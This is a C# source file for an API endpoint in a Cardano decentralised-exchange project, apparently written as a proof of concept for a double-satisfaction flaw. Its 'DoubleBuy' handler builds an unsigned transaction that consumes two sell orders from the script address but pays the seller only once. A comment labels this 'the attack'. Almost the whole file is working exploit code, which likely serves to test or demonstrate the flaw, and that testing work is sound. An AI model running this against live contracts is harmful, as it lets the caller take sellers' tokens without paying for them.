using Chrysalis.Cbor.Serialization;
using SimpleDEX.Data.Extensions;
using Chrysalis.Cbor.Types;
using Chrysalis.Cbor.Types.Cardano.Core.Common;
using Chrysalis.Cbor.Types.Plutus.Address;
using Chrysalis.Tx.Models;
using Chrysalis.Tx.Models.Cbor;
using Chrysalis.Wallet.Models.Enums;
using FastEndpoints;
using SimpleDEX.Data.Models.Cbor;
using SimpleDEX.Offchain.Models;
using SimpleDEX.Offchain.Templates;
using Address = Chrysalis.Cbor.Types.Plutus.Address.Address;
using Credential = Chrysalis.Cbor.Types.Plutus.Address.Credential;
using Transaction = Chrysalis.Cbor.Types.Cardano.Core.Transaction.Transaction;
using TransactionInput = Chrysalis.Cbor.Types.Cardano.Core.Transaction.TransactionInput;
using WalletAddress = Chrysalis.Wallet.Models.Addresses.Address;

namespace SimpleDEX.Offchain.Endpoints;

public class DoubleBuy(ICardanoDataProvider provider) : Endpoint<DoubleBuyRequest, DoubleBuyResponse>
{
    public override void Configure()
    {
        Post("/api/v1/transactions/double-buy");
        AllowAnonymous();
    }

    public override async Task HandleAsync(DoubleBuyRequest req, CancellationToken ct)
    {
        string scriptAddress = Config["ScriptAddress"]!;
        string scriptRefTxHash = Config["ScriptRef:TxHash"]!;
        ulong scriptRefTxIndex = ulong.Parse(Config["ScriptRef:TxIndex"]!);

        // Parse both order out refs (format: "txhash#index")
        string[] partsA = req.OrderOutRefA.Split('#');
        string[] partsB = req.OrderOutRefB.Split('#');

        TransactionInput orderUtxoRefA = new(Convert.FromHexString(partsA[0]), ulong.Parse(partsA[1]));
        TransactionInput orderUtxoRefB = new(Convert.FromHexString(partsB[0]), ulong.Parse(partsB[1]));
        TransactionInput scriptRefUtxo = new(Convert.FromHexString(scriptRefTxHash), scriptRefTxIndex);

        // Fetch order UTxOs to read seller address from datum
        List<ResolvedInput> utxos = await provider.GetUtxosAsync([scriptAddress]);

        ResolvedInput orderUtxoA = utxos.First(u =>
            u.Outref.TransactionId.SequenceEqual(Convert.FromHexString(partsA[0]))
            && u.Outref.Index == ulong.Parse(partsA[1]));

        OrderDatum orderDatum = CborSerializer.Deserialize<OrderDatum>(orderUtxoA.Output.Datum()!);
        string sellerAddress = PlutusAddressToBech32(orderDatum.Destination, provider.NetworkType);

        // Parse ask subject
        (byte[] askPolicyId, byte[] askAssetName) = ParseSubject(req.AskSubject);

        // Build SINGLE payment value — this is the attack: pay once for two orders
        Value paymentValue;
        if (askPolicyId.Length == 0)
        {
            paymentValue = new Lovelace(req.AskPrice);
        }
        else
        {
            TokenBundleOutput tokenBundle = new(new Dictionary<byte[], ulong>
            {
                { askAssetName, req.AskPrice }
            });
            MultiAssetOutput multiAsset = new(new Dictionary<byte[], TokenBundleOutput>
            {
                { askPolicyId, tokenBundle }
            });
            paymentValue = new LovelaceWithMultiAsset(new Lovelace(0), multiAsset);
        }

        // Build unsigned transaction: two inputs, one output
        TransactionTemplate<DoubleBuyRequest> template = DoubleBuyTemplate.Create(
            req, provider, scriptAddress, sellerAddress,
            orderUtxoRefA, orderUtxoRefB, scriptRefUtxo, paymentValue);
        Transaction unsignedTx = await template(req);

        string unsignedTxCbor = Convert.ToHexString(CborSerializer.Serialize(unsignedTx)).ToLowerInvariant();

        await Send.ResponseAsync(new DoubleBuyResponse(unsignedTxCbor), cancellation: ct);
    }

    private static string PlutusAddressToBech32(Address plutusAddr, NetworkType networkType)
    {
        VerificationKey vk = (VerificationKey)plutusAddr.PaymentCredential;
        byte[] paymentHash = vk.VerificationKeyHash;

        byte[]? stakeHash = plutusAddr.StakeCredential switch
        {
            Some<Inline<Credential>> some => ((VerificationKey)some.Value.Value).VerificationKeyHash,
            _ => null
        };

        AddressType addrType = stakeHash is not null
            ? AddressType.Base
            : AddressType.EnterprisePayment;

        NetworkType headerNetwork = networkType is NetworkType.Mainnet
            ? NetworkType.Mainnet
            : NetworkType.Testnet;

        return new WalletAddress(headerNetwork, addrType, paymentHash, stakeHash).ToBech32();
    }

    private static (byte[] PolicyId, byte[] AssetName) ParseSubject(string subject)
    {
        if (string.IsNullOrEmpty(subject))
            return ([], []);

        string policyIdHex = subject[..56];
        string assetNameHex = subject[56..];
        return (Convert.FromHexString(policyIdHex), Convert.FromHexString(assetNameHex));
    }
}
